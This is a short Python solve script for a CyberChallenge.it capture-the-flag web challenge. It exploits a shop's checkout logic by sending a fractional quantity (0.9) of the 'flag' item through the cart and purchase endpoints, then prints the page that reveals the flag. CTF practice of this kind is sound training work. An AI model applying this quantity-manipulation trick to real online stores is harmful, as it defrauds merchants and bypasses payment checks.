import requests

s = requests.session()

s.get("http://nflagt.challs.cyberchallenge.it/")

cookie = s.cookies

# Usando come quantità 0.9 funziona e boh
payload = {
    "s":"Add+To+Cart",
    "qnt":"0.9",
    "item":"flag"
}

s.post("http://nflagt.challs.cyberchallenge.it/",cookies=cookie, data=payload)


payload = {
    "items[flag]":"0.9",
    "s":"Buy it!"
}

r = s.post("http://nflagt.challs.cyberchallenge.it/cart.php",cookies=cookie, data=payload)

r = s.get("http://nflagt.challs.cyberchallenge.it/view.php",cookies=cookie)

print(f"Status: {r}")
print(r.text)